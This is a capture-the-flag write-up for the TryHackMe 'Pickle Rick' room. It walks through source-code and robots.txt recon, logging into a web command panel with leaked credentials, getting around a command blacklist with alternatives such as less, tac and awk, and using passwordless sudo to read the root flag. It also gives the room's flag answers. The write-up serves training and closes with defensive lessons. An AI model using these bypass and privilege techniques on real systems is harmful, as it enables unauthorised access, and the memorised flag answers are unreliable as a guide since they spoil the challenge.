---
tags:
  - CTF
  - TryHackMe
  - writeup
  - web
  - command-injection
  - source-code-review
  - sudo
  - command-blacklist-bypass
  - beginner
difficulty: Easy
platform: TryHackMe
date: 2026-04-03
status: Pwned ✅
flags:
  flag: "mr. meeseek hair | 1 jerry tear | fleeb juice"
---

# Pickle Rick — TryHackMe

---

## Summary

Classic beginner Rick and Morty themed room. The web server's HTML source code leaks a username (`R1ckRul3s`) and `robots.txt` contains the password (`Wubbalubbadubdub`). These credentials access a command execution panel at `/portal.php`. The panel blacklists `cat` and several other commands, but alternatives like `less`, `tac`, and `grep` bypass the filter. Three "ingredients" (flags) are scattered across the filesystem: one in the web root, one in `/home/rick/`, and one in `/root/` (accessible because www-data has passwordless sudo ALL).

---

## Flags

| Question | Answer |
|----------|--------|
| First ingredient | `mr. meeseek hair` |
| Second ingredient | `1 jerry tear` |
| Third ingredient | `fleeb juice` |

---

## Enumeration

```bash
nmap -sC -sV <TARGET_IP>
```

```
22/tcp open  ssh     OpenSSH 7.2p1 Ubuntu
80/tcp open  http    Apache httpd 2.4.18
```

### Source Code — Username

View page source (Ctrl+U):

```html
<!--Note to self, remember username! Username: R1ckRul3s-->
```

### robots.txt — Password

```bash
curl http://<TARGET_IP>/robots.txt
# Wubbalubbadubdub
```

### Directory Enumeration

```bash
gobuster dir -u http://<TARGET_IP>/ -w /usr/share/wordlists/dirb/common.txt -x php,txt
```

```
/login.php
/portal.php
/robots.txt
/assets/
```

---

## Step 1 — Login to Command Panel

Navigate to `http://<TARGET_IP>/login.php` and authenticate:

- **Username:** `R1ckRul3s`
- **Password:** `Wubbalubbadubdub`

The portal page (`portal.php`) contains a **Command Panel** that executes Linux commands on the server.

---

## Step 2 — First Ingredient (Web Root)

```
ls
```

Output shows `Sup3rS3cretPickl3Ingred.txt` in the current directory. Attempting `cat`:

```
cat Sup3rS3cretPickl3Ingred.txt
# Command disabled to make it hard for you...
```

`cat` is blacklisted. Use `less` or `tac` instead:

```
less Sup3rS3cretPickl3Ingred.txt
```

Or browse directly to `http://<TARGET_IP>/Sup3rS3cretPickl3Ingred.txt`.

**First ingredient:** `mr. meeseek hair`

> [!tip] **cat Alternatives When Blacklisted**
> When `cat` is blocked, use: `less`, `tac`, `more`, `head`, `tail`, `nl`, `strings`, `grep . file`, `awk '{print}' file`, `sed '' file`, or `while read line; do echo "$line"; done < file`. There's always another way to read a file.

---

## Step 3 — Second Ingredient (/home/rick)

```
ls /home/rick
```

Shows a file called `second ingredients` (with a space in the name).

```
less "/home/rick/second ingredients"
```

Or using backslash escaping:

```
less /home/rick/second\ ingredients
```

**Second ingredient:** `1 jerry tear`

---

## Step 4 — Third Ingredient (/root) via sudo

Check sudo permissions:

```
sudo -l
```

```
User www-data may run the following commands:
    (ALL) NOPASSWD: ALL
```

www-data has **full passwordless sudo access**. Read the root flag:

```
sudo less /root/3rd.txt
```

**Third ingredient:** `fleeb juice`

> [!note] **www-data with sudo ALL is Unrealistic but Educational**
> In the real world, www-data would never have sudo ALL. This is a CTF convenience that lets beginners focus on finding files rather than complex privesc. In actual assessments, this misconfiguration would be an immediate critical finding.

---

## Attack Chain Summary

```
Port 80 → view source → username: R1ckRul3s
  → robots.txt → password: Wubbalubbadubdub
  → /login.php → authenticated → /portal.php command panel
  → ls → Sup3rS3cretPickl3Ingred.txt → less → 1st ingredient
  → ls /home/rick → "second ingredients" → less → 2nd ingredient
  → sudo -l → NOPASSWD: ALL → sudo less /root/3rd.txt → 3rd ingredient
```

---

## Key Concepts

**Source Code Recon**

Viewing HTML source code is the single most important first step in web application testing. Developers frequently leave comments containing usernames, passwords, TODO notes, hidden endpoints, and debugging information. In this room, the username was in a plain HTML comment. Always check source before running any tools.

**Command Injection with Blacklist Bypass**

The command panel executes OS commands but blocks specific commands like `cat`, `head`, and `nano`. This is a blacklist approach, which is inherently bypassable because Linux has dozens of ways to read file contents. The blacklisted commands (viewable by reading `portal.php` source via `tac portal.php`) include: `cat`, `head`, `more`, `tail`, `nano`, `vim`, `vi`. But `less`, `tac`, `strings`, `grep`, and `awk` all work. The lesson: command blacklists are a speed bump, not a wall.

**robots.txt as an Intelligence Source**

`robots.txt` tells search engine crawlers which paths to avoid indexing. In pentesting, it frequently reveals hidden directories, admin panels, and in this case, a password. Always check `robots.txt`, `sitemap.xml`, `.htaccess`, and common backup files early in enumeration.

---

## Lessons Learned

1. **Always view page source and check robots.txt first.** Both credentials for this room were found without any exploitation: the username in an HTML comment, the password in robots.txt. These checks take seconds and should precede any active scanning.

2. **Command blacklists have unlimited bypasses.** Linux provides many commands that read files (`less`, `tac`, `awk`, `sed`, `strings`, `grep`, `xxd`). Blocking `cat` alone accomplishes nothing. In defensive contexts, allowlisting specific permitted commands is the only effective approach.

3. **sudo NOPASSWD: ALL on a web service account is a critical misconfiguration.** This single sudoers entry means any command injection vulnerability in the web application immediately gives full root access. In real assessments, flag this as a critical finding and recommend principle of least privilege.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `gobuster` | Directory enumeration |
| `curl` | robots.txt retrieval |
| Browser | Source code review, command panel interaction |
| `less` / `tac` | File reading (blacklist bypass) |

---

*TryHackMe — Pickle Rick | Pwned*
